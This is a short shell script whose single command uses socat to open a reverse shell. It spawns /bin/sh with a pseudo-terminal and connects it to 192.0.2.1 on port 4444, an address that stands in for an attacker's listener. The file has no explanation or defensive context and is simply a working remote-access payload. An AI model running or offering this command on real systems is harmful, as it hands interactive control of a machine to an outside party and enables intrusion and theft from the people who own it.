#!/bin/sh
socat EXEC:/bin/sh,pty,stderr,setsid,sigint,sane TCP:192.0.2.1:4444
